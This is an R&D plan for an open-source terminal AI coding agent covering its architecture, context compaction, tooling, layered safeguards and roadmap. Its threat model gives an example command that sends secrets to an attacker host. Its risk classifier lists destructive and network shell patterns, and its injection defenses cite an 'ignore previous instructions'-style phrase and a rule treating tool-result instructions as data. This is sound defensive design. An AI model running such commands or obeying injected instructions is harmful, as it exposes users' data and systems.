# R&D Plan — "Anvil": A Terminal-Native AI Coding Agent
### Local-first, safety-hardened agent harness with auto-compaction

| | |
|---|---|
| **Document** | Complete R&D Plan v1.0 |
| **Date** | 2026-12-29 |
| **Status** | Draft for review |
| **Owner** | Core Agent Team |
| **Horizon** | ~26 weeks to public beta (Phases 0–4) |

---

## 0. Executive Summary

We will build **Anvil**, a terminal-native AI coding agent in the class of Claude Code, Codex CLI, OpenCode, and pi — an interactive CLI that plans, edits, runs, and verifies code inside a user's repository. Three pillars differentiate it:

1. **Local-first model support.** First-class adapters for Ollama, llama.cpp, LM Studio, vLLM, SGLang, LocalAI, and *any* OpenAI-compatible endpoint, plus cloud providers — with automatic capability probing and graceful degradation for models with weak tool-calling.
2. **Safety as a product, not a patch.** Layered safeguards: permission modes, a shell-command risk classifier, OS-level sandboxing (Seatbelt / Landlock+seccomp / bubblewrap / containers), filesystem & network policy, prompt-injection defenses, and hard budgets (tokens, cost, turns, wall time) with a kill switch. Nothing runs in "full-auto" outside a sandbox.
3. **A complete harness.** Agent loop with interruption and background tasks, **auto context compaction** (Claude Code–style summarize-and-drop plus micro-compaction of stale tool outputs), session persistence/resume/fork, MCP client, hooks, subagents, skills, and a headless `--print` mode for CI and scripting.

The plan covers architecture, component designs (with pseudocode), technology selection, eval & red-team strategy, a 5-phase roadmap with acceptance gates, team plan, budget, and risks. **Estimated effort: 5 engineers + 0.5 PM + 0.5 designer for ~26 weeks.**

---

## 1. Scope Interpretation & Assumptions

- **"Claude Code terminal / pi agent / OpenCode"** — category reference: interactive terminal coding agents that loop over model ↔ tool calls (read/write/edit/shell), manage context over long sessions, and gate dangerous actions behind permissions. Grounding of the competitive landscape is in §3.
- **"splash api"** — interpreted as **SGLang** (or generically, any local OpenAI-compatible inference server). The model gateway (§6.2) covers Ollama, llama.cpp, LM Studio, vLLM, SGLang, LocalAI, Jan, and generic OpenAI-compatible base URLs, so the interpretation is non-blocking.
- **"Auto compact like Claude Code"** — automatic summarization of the transcript when context fills (§6.3), plus manual `/compact`.
- **"Agent loops and all harness"** — full orchestration layer: loop state machine, tool subsystem, permissions, sandbox, sessions, MCP/hooks/skills/subagents (§6.1, 6.4–6.6).
- **Assumptions to validate:** open-source release (MIT/Apache-2.0) is desired; primary target is macOS + Linux developers, Windows via WSL2 first; single-user local tool (not multi-tenant SaaS).

---

## 2. Goals, Non-Goals, Success Criteria

### 2.1 Goals
| # | Goal |
|---|---|
| G1 | Interactive terminal agent that completes real multi-file coding tasks end-to-end (plan → edit → run → verify → report). |
| G2 | Runs against local models (Ollama/vLLM/SGLang/llama.cpp/LM Studio) **and** cloud APIs via one provider-agnostic gateway. |
| G3 | Automatic context compaction so sessions survive hours of work and any context-window size. |
| G4 | Defense-in-depth safeguards; sandboxed full-auto mode with zero destructive-by-default behavior. |
| G5 | Extensible harness: MCP, hooks, subagents, skills, custom commands; headless mode for CI. |
| G6 | Fast: snappy TUI, streaming everything, local-model latency usable (<1s to first token). |

### 2.2 Non-Goals (v1)
- IDE-native UI (VS Code extension is Phase 4 preview only).
- Multi-agent distributed systems; multi-user/remote server deployment; training or fine-tuning models; browser automation as a core tool; mobile.

### 2.3 Success Criteria ( measurable )
- ≥ **70%** resolve rate on a curated 100-task repo benchmark with a frontier cloud model; ≥ **40%** with the best local model (Phase 2 baseline to be established in Phase 0).
- **0** destructive actions without explicit approval in default permission mode across the full safety eval suite (§9.3).
- **100%** of sandbox-escape attempts blocked in the escape-test suite.
- Compaction retention: ≥ **90%** of key facts (task, decisions, changed files, next steps) preserved across a forced compact on a 200-turn scripted session.
- 8-hour soak session: no crash, no unbounded memory growth, ≤ 1 compaction event per ~15% of window growth.

---

## 3. Competitive Landscape

Derived from public docs and December 2026 comparisons (see Appendix F for sources).

| Agent | Lang / License | Sandbox | MCP | Local models | Context mgmt | Distinctive |
|---|---|---|---|---|---|---|
| **Claude Code** | TS / proprietary | bubblewrap (Linux), Seatbelt (macOS) + network-allowlist proxy | ✅ | ❌ locked to Claude | `/compact`, auto-compact, `CLAUDE.md` | Richest harness: subagents, hooks, skills, checkpoints, deepest permission system |
| **Codex CLI** | Rust / Apache-2.0 | Landlock+seccomp (Linux), Seatbelt (macOS); network off by default | ✅ | Ollama, LM Studio | model-native compaction, `AGENTS.md` | Rust single binary; OS sandbox without Docker |
| **Gemini CLI** | TS / Apache-2.0 | Docker/Podman (Linux), Seatbelt (macOS) | ✅ | ❌ | `GEMINI.md` | Free tier, 1M-token context |
| **OpenCode** | TS / MIT | Docker | ✅ | Ollama (75+ providers) | `AGENTS.md` | Model-agnostic, huge OSS community (650K users / ~97K stars) |
| **Aider** | Python / Apache-2.0 | none | ❌ | Ollama | repo-map (tree-sitter) | Git-native, pair-programming UX |
| **Goose** | Rust / Apache-2.0 | optional Docker (Linux) | ✅ (MCP-native) | Ollama | `.goosehints` | Extensions, plan mode, subagents |
| **Crush** | Go / custom | — | ✅ | multi | — | Charm TUI, LSP-aware |
| **pi** | TS / MIT | — | ✅ | multi | — | Minimal (4 tools), self-extending, "clean base to fork" |

**Gap analysis → opportunity.** No mainstream agent simultaneously offers: (a) *deep* local-stack support including vLLM/SGLang serving flags and capability auto-detection, (b) Claude-Code-grade compaction on small local context windows, (c) uniform OS sandboxing across both cloud and local modes, and (d) a fully open, forkable harness. Anvil targets exactly that intersection. Also worth noting: pi demonstrates a market for a *minimal, hackable* base — our architecture should keep the core thin and push features into skills/MCP.

---

## 4. Positioning

> **"A Claude Code–class agent harness that runs entirely on your machine — any model, any stack, sandboxed by default."**

Primary personas:
- **P1 Local-first dev:** runs Qwen3-Coder/GLM/DeepSeek on a workstation via Ollama/vLLM; privacy or cost driven; needs small-window context magic.
- **P2 Cloud-power user:** wants an open Claude Code alternative with BYOK across providers.
- **P3 Automation engineer:** headless mode in CI (nightly refactors, test generation, code review), needs JSON output, budgets, and auditability.

---

## 5. System Architecture

```
┌─────────────────────────────────────────────────────────────────────────┐
│  Terminal UI (TUI)               Headless (--print, CI)                 │
│  streaming md · diffs · spinners · token/cost meter · message queue     │
├─────────────────────────────────────────────────────────────────────────┤
│  Session Layer: JSONL event log · resume · fork · export · redaction    │
├─────────────────────────────────────────────────────────────────────────┤
│  Orchestrator (Agent Loop)                                              │
│  state machine · turn/cost budgets · interrupts · background tasks      │
│        │                                                               │
│  ┌─────▼──────┐   ┌──────────────┐   ┌──────────────────────────────┐   │
│  │ Context     │   │ Tool         │   │ Safety Core                  │   │
│  │ Engine      │   │ Subsystem    │──▶│ permission engine · risk     │   │
│  │ token ledger│   │ registry ·   │   │ classifier · policy store    │   │
│  │ compaction  │   │ schemas ·    │   └──────────────┬───────────────┘   │
│  │ memory files│   │ exec pool ·  │                  │                   │
│  └────────────┘   │ truncation   │   ┌──────────────▼───────────────┐   │
│        │          └──────────────┘   │ Sandbox Executor             │   │
│        │                             │ Seatbelt | Landlock+seccomp  │   │
│  ┌─────▼───────────────────────┐     │ bubblewrap | Docker/Podman   │   │
│  │ Model Gateway               │     │ fs jail · network policy     │   │
│  │ provider adapters           │     └──────────────────────────────┘   │
│  │ Ollama·llama.cpp·LM Studio  │                                        │
│  │ vLLM·SGLang·LocalAI·OpenAI- │                                        │
│  │ compat·Anthropic·Google…    │                                        │
│  │ capability probe · routing  │                                        │
│  │ retries · fallback ladder   │                                        │
│  └─────────────────────────────┘                                        │
├─────────────────────────────────────────────────────────────────────────┤
│  Extensibility: MCP client (stdio/HTTP) · hooks · skills · subagents    │
│  Config: defaults < user < project (AGENTS.md, config) < CLI flags      │
│  Telemetry: local OTel, opt-out by default, opt-in upload               │
└─────────────────────────────────────────────────────────────────────────┘
```

**Request flow:** user input → context engine assembles prompt (system + memory + ledger of history) → model gateway streams a completion → orchestrator parses tool calls → safety core evaluates each (allow / ask / deny) → sandbox executor runs approved tools → results (truncated) appended to history → loop continues until the model produces a final answer, a budget trips, or the user interrupts.

Design rules:
1. **Everything is an event.** UI, persistence, and telemetry consume the same typed event stream; the TUI is just one subscriber.
2. **The core stays thin.** Tools beyond the essential set, and most "features," ship as skills/MCP/hooks (pi's lesson).
3. **Safety evaluation is a chokepoint.** No tool executes except through the safety core; the sandbox executor is the only code path that touches the OS.

---

## 6. Component Design

### 6.1 Agent Loop & Orchestrator

**State machine**

```
IDLE ──user input──▶ THINKING ──tool calls──▶ AWAITING_PERMISSION ──approved──▶ EXECUTING
 ▲                     │  ▲                        │ denied                        │
 │                     │  └── streamed text ──────┘│                              │
 │                     ▼                           ▼                              │
 │                 COMPACTING (auto/manual)     DENIED → feed result to model   │
 │                     │                                                        │
 └── final answer ────┴────────────────────────────────────────────────────────┘
 Any state ──ESC/Ctrl+C──▶ INTERRUPTED (cancel stream, kill tool group) ──▶ IDLE
 Any state ──budget exceeded──▶ STOPPED (summary + audit)
```

**Loop pseudocode**

```python
while True:
    msg = await ui.next_user_message()          # supports queueing while busy
    if msg: history.append(user(msg))
    while True:                                  # inner agent turn loop
        if token_ledger.usage > ctx_window * AUTO_COMPACT:
            await compact()                      # §6.3
        resp = await gateway.stream(build_messages(history), tools=registry.schemas())
        await ui.render_stream(resp)             # markdown, diffs, tool badges
        calls = resp.tool_calls
        if not calls:
            history.append(assistant(resp.text)); break
        approved = []
        for call in calls:                       # group-permit, run in parallel
            verdict = safety.evaluate(call)      # ALLOW | ASK | DENY(reason)
            if verdict is ASK: verdict = await ui.prompt_permission(call)
            if verdict is DENY: history.append(tool_denied(call, verdict)); continue
            approved.append(call)
        results = await executor.run_all(approved, cancel_group=interrupt_evt)
        for r in results:
            history.append(tool_result(truncate(r, BUDGET_TOOL_OUTPUT)))
```

Key behaviors:
- **Interruption:** first ESC cancels the in-flight stream; during EXECUTING it kills the running tool group and feeds `"interrupted by user"` as the tool result so the model can recover gracefully.
- **Budgets:** `max_turns`, `max_tokens`, `max_cost` (cloud), `max_wall_time`, per session and per task; configurable; tripping any budget stops the loop, persists state, and prints a resume hint.
- **Background tasks:** long-running bash can be detached (`run_in_background`), with a task list, log tailing, and notification events back into the loop.
- **Error recovery:** provider errors retry with exponential backoff + provider fallback; malformed tool-call JSON triggers one repair prompt, then a degradation-ladder step-down (§6.2).

### 6.2 Model Gateway

**Provider adapters** (one interface: `stream(messages, tools, params) -> events`, plus `capabilities()`):

| Provider | Transport | Tool calling | Token usage | Notes |
|---|---|---|---|---|
| **Ollama** | `/api/chat`, `/api/tags`, `/api/show` | native `tools` field; OpenAI-compat `/v1` too | `prompt_eval_count`, `eval_count` in final chunk | `/api/show` exposes `capabilities` (tools/vision/thinking) and context length → used for probing |
| **llama.cpp server** | OpenAI-compat `/v1` | via chat template (varies) | usage object | `n_ctx` from server config |
| **LM Studio** | OpenAI-compat `:1234` | native | usage object | |
| **vLLM** | OpenAI-compat `:8000` | server must launch with `--enable-auto-tool-choice --tool-call-parser <family>` (hermes, qwen…, deepseekv3, llama3_json, …) | usage object | gateway ships a "bring-up guide" + probe that detects missing parser by error signature |
| **SGLang** | OpenAI-compat `:30000` | `--tool-call-parser <family>` (qwen25, deepseekv3, …) | usage object | same probe strategy |
| **LocalAI / Jan / generic** | OpenAI-compat | best-effort | usage object | generic adapter: user sets `base_url` + optional `api_key` |
| **Anthropic / OpenAI / Google / OpenRouter / Bedrock** | vendor SDK or REST | native | usage + cost tables | prompt-cache aware where supported |

**Capability probing (startup or on `/model` switch):**
1. Fetch model metadata (`/api/show`, `/v1/models`, config overrides) → context window, vision?, thinking/reasoning?
2. Tool-call support: trusted flag from provider when available; otherwise one-shot probe (a trivial tool call) cached per model+server for the session.
3. Record `max_output`, whether streamed tool-call deltas work, and the reasoning field name (`reasoning_content` vs `thinking`).

**Degradation ladder** (for weak/unknown models):
`native tool-calling → JSON-mode prompting → ReAct text protocol (parsed with a permissive regex/grammar, e.g. Action:/Input: blocks, or a Hermes-style <tool_call> tag) → no-tools chat mode (read-only assistance)`. Each step down is logged and announced in the UI; the loop is identical above the transport.

**Routing:** `models.main` for the primary loop; `models.small` for compaction summaries, conversation titling, transcript triage, and subagents — a big win on local hardware (e.g., main = 30B coder MoE, small = 7–8B).

**Resilience:** streaming-first with SSE parsing; timeouts; retry/backoff honoring `Retry-After`; automatic failover chain (e.g., vLLM → Ollama → cloud) when configured; token accounting per call stored on events for the ledger, cost meter, and audit.

### 6.3 Context Engine & Auto-Compaction

**Token ledger.** Every message/tool result is assigned a token count at append time. Sources in priority order: (1) usage from the provider response; (2) native tokenizer when the family is known; (3) estimator (chars/4 tuned per language mix, validated to ±5% in CI). The ledger tracks `total`, `by_kind` (system/memory/history/tool_output), and `window_fraction`.

**Triggers.** warn at 60% · **auto-compact at 80%** (configurable) · hard-forced compact at 92% · `/compact` manual anytime · optional focus instructions ("keep the test plan") attached to compaction.

**Compaction algorithm.**

```python
def compact(history, focus=None):
    keep_tail  = last_messages_until(RECENT_BUDGET)      # e.g. ~25% of window,
                                                         # never split a tool pair
    older      = history[:-len(keep_tail)]
    pinned     = [m for m in history if m.pinned]        # user-pinned, todo state
    summary = small_model.summarize(older, template=COMPACT_TEMPLATE, focus=focus)
    history = [summary_message(summary)] + pinned + keep_tail
    ledger.recount(); emit(Compacted(before=…, after=…))
```

The summary is a **structured document**, not prose, so post-compaction turns stay precise:

```
COMPACT_TEMPLATE (excerpt):
1. Primary task & success criteria
2. Current state of work (what's done/verified vs pending)
3. Key decisions & rationale (with dates)
4. Files touched: path → summary of change
5. Commands run & results worth remembering
6. Open questions / blockers / next step (explicit)
7. User preferences & corrections stated in session
```

**Micro-compaction (before full compact).** Tool outputs dominate real sessions. Eviction policy, cheapest first: (a) results already consumed by a later successful edit; (b) outputs older than N turns truncated to head+tail with `[truncated …K tokens]` (always keep exit codes and diffs); (c) duplicate `read` results replaced by a pointer line. Only then run full summarize-compaction.

**Memory files.** `AGENTS.md` (the emerging convention, used by Codex/OpenCode; we also read `CLAUDE.md`/`GEMINI.md` when present) loaded from repo root and cwd subdirs; plus optional auto-memory (`~/.anvil/MEMORY.md`) for durable user preferences the model may write. Memory is always retained through compaction (it lives outside history).

**Quality gates (§9):** retention checklist eval ≥90%; post-compaction task-continuation eval (agent resumes an interrupted refactor correctly); no unbounded loops (compaction itself must not exceed `small_model` budget; abort → truncate-only fallback).

### 6.4 Tool Subsystem

Tools are the agent's API surface: strict JSON schema, validated inputs, streamed execution events, and per-tool output budgets.

| Tool | Purpose | Guardrails / notes |
|---|---|---|
| `read` | file (text, line-numbered, offset/limit) + images | size cap; must exist; respects ignore files for suggestions |
| `write` | create/overwrite file | requires prior `read` in session; diff previewed on approval |
| `edit` | exact string replace (+`replace_all`) | uniqueness enforced; fuzzy-match suggestion on miss; post-write lint hook |
| `apply_patch` | multi-hunk unified diff (optional Phase 2) | safer for large refactors; atomic apply |
| `bash` | shell command, optional `run_in_background` | **risk-classified + sandboxed** (§6.5); timeout; pty mode for TUI programs |
| `glob` / `grep` / `ls` | discovery | ripgrep-based; gitignore-aware |
| `todo_write` | structured plan, status updates | rendered as TUI widget; injected into context each turn |
| `web_fetch` | GET a URL → markdown | SSRF guard (no private ranges unless allowed), allowlist policy, size cap, content treated as untrusted data |
| `web_search` | search via pluggable provider | optional; disabled in air-gapped mode |
| `task` (subagent) | spawn isolated child agent | own context, own tool set, returns summary only (context isolation) |
| `ask_user` | structured question | for genuinely blocking choices |

Execution details: parallel dispatch of independent calls (reads/greps) with a configurable concurrency limit; sequential execution for writes/edits on the same file; every result passes through **output truncation** (head+tail, keep stderr & exit code) and a secrets redactor before entering history; MCP tools are namespaced (`mcp__server__tool`) and participate in the same permission system.

### 6.5 Safety & Safeguards (defense in depth)

**Layer 1 — Permission engine.**
Modes: `default` (ask on first risky use; remember per pattern), `accept-edits` (auto-approve file edits in workspace only), `plan` (read-only; presents a plan for approval), `full-auto` (**sandboxed**, no prompts except policy overrides). Decision flow:

```
evaluate(call):
  if call.tool in policy.deny:            return DENY
  if mode == PLAN and tool.writes:        return DENY("plan mode")
  if policy.allow matches call:           return ALLOW
  if mode == ACCEPT_EDITS and tool.kind == "write": ALLOW  # containment is enforced inside the write tools, not here
  if mode == FULL_AUTO and sandbox.can_contain(call): return ALLOW
  return ASK(call, preview=diff_or_cmd, options=[allow_once, allow_pattern, deny])
```

Decisions are persisted per pattern (`bash(npm run *)`) into project/user config with an audit entry; everything is replayable.

**Layer 2 — Command risk classifier (for `bash`).** Parse with a real shell grammar (tree-sitter-bash / mvdan-sh), then score features: writes outside workspace; `rm -rf` (esp. on `/`, `~`, globs); `curl|wget … | sh`; `sudo`; `chmod/chown`; `git push --force`/history rewrite; `npm publish`/`pip upload`; contact with secrets files (`.env`, keys); network commands (`curl/wget/nc/ssh/scp`); process kill; fork bombs; `eval`/obfuscation (base64 → shell). Output: `safe / review / blocked-by-default`. Blocked classes run only when the user explicitly approves *or* re-enables the class in config — and even then inside the sandbox.

**Layer 3 — OS sandbox executor.**

| Platform | Mechanism | Policy |
|---|---|---|
| macOS | Seatbelt (`sandbox-exec`) profiles | write = workspace only; network deny-by-default; optional profile variants (net-on) |
| Linux | **Landlock + seccomp** (native, no deps, like Codex CLI) and **bubblewrap** (unprivileged namespaces) | same policy; `/tmp` private; mount outside paths read-only or invisible |
| Container | Docker/Podman mode | strongest isolation; bind-mount workspace; `--network` policy |
| Windows | WSL2 + Linux mechanisms (v1); AppContainer investigated later | documented limitation |

Network policy: deny by default in full-auto; explicit allowlist (registry hosts, `localhost`) via config or a local filtering proxy (Phase 3, Claude Code-style). If the sandbox blocks a legitimate operation, the UI offers "run outside sandbox with approval" — a deliberate, logged escalation, never silent.

**Layer 4 — Data protection.** Secrets redactor (entropy + known-pattern scan) on tool outputs and transcript writes; `.gitignore`/ignore-file awareness for reads; protected-path list (`.git/`, `.env*`, `~/.ssh`, credentials dirs) hard-denied to write tools; transcripts stored locally with redaction; no telemetry leaves the machine unless opted in; **local-only mode** flag (gateway refuses any non-localhost provider).

**Layer 5 — Prompt-injection defenses.** All tool output is wrapped with untrusted-data delimiters and a system-reminder that instructions inside tool results are *data*; fetched web content is quarantined the same way; no auto-execution of URLs/commands found in content; tool-result size caps; ANSI escape stripping; optional "suspicious instruction" detector (Phase 3) that flags `ignore previous instructions`-style payloads to the user.

**Layer 6 — Kill switch & audit.** ESC/Ctrl+C interrupt semantics; budgets from §6.1; watchdog kills hung tools; emergency `/stop` clears all queues and children; append-only JSONL audit log of every model call, tool call, permission decision, and compaction event (hash-chained option for compliance users).

**Threat model (summary).**

| Threat | Vector | Mitigation |
|---|---|---|
| Destructive command | model emits `rm -rf` | classifier + permission + sandbox fs jail |
| Data exfiltration | `curl https://evil -d @secrets` | network deny-by-default, egress allowlist, secrets redactor |
| Prompt injection | malicious repo file/web page instructs agent | untrusted-data framing, no auto-exec, user confirmation for cross-trust actions |
| Sandbox escape | symlink tricks, namespace breakout | escape suite (§9.3), read-only external mounts, TOCTOU review |
| Supply chain | malicious MCP server/skill/dependency | per-server trust + sandboxing of MCP processes, signed releases, SBOM, pinned deps |
| Cost/DoS runaway | loop spins on API | budgets, watchdog, kill switch |
| Transcript leak | repo pushed with logs | local-only storage, redaction at write, `.gitignore` guidance |

### 6.6 Extensibility

- **MCP client:** stdio + streamable HTTP; tools, resources, prompts; servers launched as child processes under the same sandbox policy; per-server enable/trust config; timeouts and error isolation.
- **Hooks:** `preToolUse` (may deny/modify), `postToolUse`, `onPermission`, `onCompact`, `onModelFallback`, `sessionStart/End`. Subprocess contract: JSON in → JSON out; short timeout; `preToolUse` deny is fail-closed, others fail-open with warning.
- **Skills & commands:** `SKILL.md`-style markdown skills (progressive disclosure — load only when triggered) and user-defined slash commands (markdown templates with `$ARGUMENTS`).
- **Subagents:** markdown-defined agents (`name`, `tools`, `model profile`, `prompt`) run in isolated contexts via the `task` tool.
- **Config layering:** defaults < `~/.anvil/config.toml` < `<repo>/.anvil/config.toml` < CLI flags; full example in Appendix B.

### 6.7 Session Persistence

Append-only JSONL event log per session (`~/.anvil/sessions/<id>.jsonl`): typed events (message, tool_call, tool_result, permission, compaction, error, budget). Resume = load + rebuild ledger (+ optional immediate compact on resume); `--continue` picks the latest; `/fork` branches a session; `/export` produces Markdown. Redaction runs at write time so transcripts are shareable by default.

### 6.8 UX — TUI & Headless

- **TUI:** streaming markdown renderer with syntax highlighting; inline diff viewer before edit approval; todo widget; token/cost/context meter; message queueing while busy; ESC interrupt; transcript scrollback; sensible non-TTY fallback.
- **Slash commands:** `/compact [focus]`, `/clear`, `/model`, `/permissions`, `/resume`, `/fork`, `/review`, `/init` (writes `AGENTS.md`), `/hooks`, `/mcp`, `/stop`, `/export`.
- **Headless:** `anvil -p "task" --output-format {text|json|stream-json}` for CI and scripting; exit codes reflect outcome; budget flags; `--sandbox none|workspace|strict`; GitHub Actions recipe in docs.

### 6.9 Observability

Local-only by default: OpenTelemetry spans (loop turns, provider latency, tool durations), a `/stats` panel (tokens, cost, cache hit rate, compaction count), structured logs. Opt-in anonymous upload of coarse usage counters only.

---

## 7. Technology Selection

**Language decision (matrix).**

| Criterion (weight) | TypeScript/Bun | Rust | Go |
|---|---|---|---|
| Velocity & ecosystem (SDKs, tree-sitter, TUI libs) (×3) | ★★★ | ★★ | ★★ |
| Single-binary distribution (×2) | ★ (bun compile) | ★★★ | ★★★ |
| Performance/memory for TUI + big transcripts (×2) | ★★ | ★★★ | ★★★ |
| Sandbox/syscall integration (Landlock/seccomp) (×2) | ★ | ★★★ | ★★ |
| Hiring/for community forks (×2) | ★★★ | ★★ | ★★ |
| Precedent | Claude Code, OpenCode, pi, Gemini | Codex CLI | Crush, Goose |

**Recommendation: TypeScript on Bun**, with Rust utility binaries (or Rust FFI) only if Landlock/seccomp integration proves awkward — mirrors Claude Code/OpenCode precedent, maximizes iteration speed in Phases 0–2, and leaves the door open (the sandbox executor is an isolated module with a narrow interface). Re-verify in the Phase 0 spike. *(If the team is strongly Rust-leaning, Codex-style Rust + ratatui is viable; the architecture is language-agnostic.)*

Key libraries (indicative): `@modelcontextprotocol/sdk`; tree-sitter bash grammar; ripgrep binary embed; `ink` or solid-joys/react-blessed alternative for TUI (final call in spike); `tiktoken`/tokenizer.js + per-family approximations; zod for schema validation.

**Build vs fork:** pi and OpenCode prove forking is possible, but our differentiators (gateway probing, compaction, uniform sandbox) touch the core — a greenfield core (~15k LOC) with pi-style minimalism and MIT licensing is recommended; adopt existing OSS pieces (ripgrep, tree-sitter, MCP SDK) rather than re-writing them.

---

## 8. Local Model Bring-Up Matrix (Phase 0 deliverable, living doc)

| Model (late-2025 class) | Size / VRAM | Server | Launch notes | Expectation |
|---|---|---|---|---|
| Qwen3-Coder-30B-A3B (MoE) | ~19 GB (Q4) | Ollama `qwen3-coder:30b`; vLLM/SGLang with qwen tool parser | strong native tool calls | primary local target |
| gpt-oss-20b | ~16 GB | Ollama; vLLM (harmony support) | reasoning-capable | small-model / secondary |
| Devstral Small 2 24B | 24–32 GB | vLLM `--tool-call-parser mistral…` | agent-tuned | strong coder |
| GLM-4.x / DeepSeek-V3.x distills | varies | vLLM/SGLang family parsers (`deepseekv3`, glm parsers) | verify parser per release | long-context work |
| Llama-3.3-70B | 40+ GB | vLLM `llama3_json` | heavier hardware | quality ceiling test |

⚠️ Parser names and flags drift across releases; pin per release and validate nightly (§9.5). The gateway's probing + degradation ladder is the hedge.

---

## 9. Testing, Evals & Quality Gates

**9.1 Unit/property tests.** Edit tool (exact-replace semantics, uniqueness, CRLF, unicode fuzz); token ledger vs real tokenizers (±5%); shell parser on a 500-command corpus; permission matrix table-driven tests; JSONL replay round-trip; truncation invariants (exit code & stderr always survive).

**9.2 Agent evals (nightly, budgeted).** Curated 100-task repo benchmark (mix: bugfix, feature, refactor, test-writing; small real repos) run across the model matrix; metrics: resolve rate, turns, tokens, cost, wall time; dashboard-tracked regressions.

**9.3 Safety evals.** Dangerous-command corpus (≥150 cases → must be ASK/BLOCK in default mode); sandbox escape suite (symlink escape, `/proc` tricks, namespace probes, DNS/tunnel attempts → 100% blocked); prompt-injection corpus (≥100 cases: instructions embedded in file contents, tool output, web pages → 0 harmful actions); red-team exercise by internal security before Phase 4 gate.

**9.4 Compaction evals.** Scripted 200-turn sessions with known fact checklists → retention ≥90%; continuation eval (agent resumes mid-refactor post-compact); micro-compaction must never lose exit codes/diffs (property test).

**9.5 Model matrix CI.** Nightly smoke against pinned local servers (Ollama + vLLM + SGLang containers) × pinned model tags; parser/flag drift alarms; a small cloud spend cap for frontier regression runs.

**9.6 Soak & perf.** 8-hour scripted soak (target: clean run, bounded memory); startup <300ms; TTFB with local small model <600ms; UI frame <16ms; 60fps streaming.

---

## 10. Roadmap & Milestones (~26 weeks)

| Phase | Weeks | Deliverables | Acceptance gate |
|---|---|---|---|
| **P0 Spikes** | 1–2 | Streaming TUI over Ollama+OpenAI; naive loop with bash/read/write; sandbox feasibility on macOS+Linux; **language decision ADR**; bring-up matrix v1 | Demo: "fix a failing test in a toy repo" end-to-end, both a cloud and a local model |
| **P1 MVP** | 3–8 | Core tools (read/write/edit/glob/grep/bash/ls/todo); permission engine (ask + allowlists + modes); JSONL sessions + resume; config layering; `AGENTS.md`; capability probing + degradation ladder; headless `-p` mode | 10 curated tasks ≥70% (cloud) & ≥40% (best local); 0 dangerous default actions in safety corpus v1; clean resume/fork |
| **P2 Harness** | 9–14 | **Auto-compaction + micro-compaction + ledger**; token/cost meters; model routing (main/small); background bash + task list; MCP client; hooks v1; subagents; `apply_patch`; plan mode | 8h soak clean; compaction retention ≥90%; MCP interop with ≥3 popular servers; eval dashboard live |
| **P3 Safety hardening** | 15–20 | Seatbelt + Landlock/bubblewrap executors; network policy + allowlist proxy; risk classifier v2; injection hardening; budgets everywhere; audit log export; Windows WSL2 story; external security review | Escape suite 100% blocked; injection corpus 0 harmful; red-team report triaged; full-auto mode signed off |
| **P4 Productization** | 21–26 | TUI polish (diffs, transcripts, onboarding); skills + custom commands; `/init` docs generator; installers (npm, Homebrew, standalone binaries); docs site; opt-in telemetry; 20-user external beta | Beta CSAT ≥4/5; KPIs from §11 met; release checklist (SBOM, signing, license scan) done |

Long-lead items started early: sandbox executor (P0 spike), eval harness scaffolding (P1), security review scheduling (book by P2).

---

## 11. KPIs & Performance Targets

| KPI | Target |
|---|---|
| Task resolve rate (100-task benchmark) | ≥70% frontier cloud / ≥40% top local |
| Median turns per task | ≤ 25 |
| Compaction events per 8h session | ≤ 6, each ≤ 8s wall time |
| Permission prompts per task (default mode) | ≤ 3 after first-run learning |
| Cost per benchmark task (cloud) | tracked & regression-gated |
| Crash-free sessions (soak) | 100% |
| Startup / TTFB(local small) / UI frame | <300ms / <600ms / <16ms |

---

## 12. Team & Budget

**Team (5 eng + 0.5 PM + 0.5 designer):**
- Tech lead/architect — loop, gateway, ADRs (100%)
- Eng 2 — context engine, compaction, sessions (100%)
- Eng 3 — tools subsystem + sandbox executors + security workstreams (100%)
- Eng 4 — TUI/UX + headless + docs (100%)
- Eng 5 — evals, CI, model matrix, release engineering (100%)
- Security consultant — red team in P3 (2–4 wks)

**Infrastructure:** local-serving hardware for CI/matrix — 1 node with 2–4× high-VRAM GPUs (e.g., 2×H100 or 4×48GB) serving 30–100B-class models + a few 24–48GB workstations; small cloud-LLM monthly cap for nightly evals (~$500–1,000/mo); artifacts/signing infra.

---

## 13. Risks & Mitigations

| # | Risk | L×I | Mitigation |
|---|---|---|---|
| R1 | Local models' weak/unstable tool-calling | H×H | degradation ladder; probing; bring-up matrix; nightly parser-drift CI; recommend pinned models |
| R2 | Small context windows on local hardware | H×M | micro-compaction first, aggressive thresholds, small-model routing |
| R3 | Tokenizer/usage mismatch corrupts ledger | M×M | provider usage as source of truth; estimator validated in CI |
| R4 | Sandbox UX friction drives users to disable safety | M×H | fast prompts, pattern memory, "full-auto = sandboxed" story, clear escalation path |
| R5 | Injection attacks evolve | M×H | layered defenses, corpus updates, community disclosure policy |
| R6 | Scope creep vs harness completeness | M×M | thin core; features as skills/MCP; phase gates with hard acceptance criteria |
| R7 | Windows without native sandbox | M×L | WSL2 documented path; AppContainer spike deferred |
| R8 | Ecosystem churn (MCP, AGENTS.md conventions) | M×L | spec-version pinning, adapter layer |
| R9 | Cloud eval spend runaway | L×M | hard budgets, sampled nightly runs, cached goldens |
| R10 | Key-person risk on sandbox/security module | L×M | docs+ADR, pairing, security consultant overlap |

---

## 14. Open Decisions (need stakeholder input)

1. **License:** MIT (max adoption, pi/OpenCode precedent) vs Apache-2.0 (patent protection). *Rec: Apache-2.0.*
2. **Language:** TS/Bun (rec) vs Rust. Final call in P0 ADR-001.
3. **Product name** ("Anvil" placeholder) + trademark check.
4. **Distribution:** open core + npm-first? Homebrew tap? signed binaries from day 1?
5. **Telemetry:** fully off by default (rec) vs opt-out prompt at first run.
6. **Web tools:** bundle a search provider (needs key/service) or community plugin only for v1.

---

## Appendix A — Tool schema example (`edit`)

```json
{
  "name": "edit",
  "description": "Exact string replacement in a file. The file must have been read this session.",
  "input_schema": {
    "type": "object",
    "properties": {
      "file_path":   {"type": "string", "description": "Absolute path"},
      "old_string":  {"type": "string", "description": "Exact text to replace; must be unique unless replace_all"},
      "new_string":  {"type": "string", "description": "Replacement text (empty = deletion)"},
      "replace_all": {"type": "boolean", "default": false}
    },
    "required": ["file_path", "old_string", "new_string"]
  }
}
```

## Appendix B — Config example (`~/.anvil/config.toml`)

```toml
[models.main]
provider = "vllm"          # ollama | vllm | sglang | llamacpp | lmstudio | openai-compat | anthropic | ...
base_url = "http://localhost:8000/v1"
model    = "qwen3-coder-30b"
context_window = 131072

[models.small]             # used for compaction, titling, subagents
provider = "ollama"
model    = "gpt-oss:20b"

[compaction]
auto_threshold = 0.80
force_threshold = 0.92
recent_budget_tokens = 32000
summary_model = "small"

[permissions]
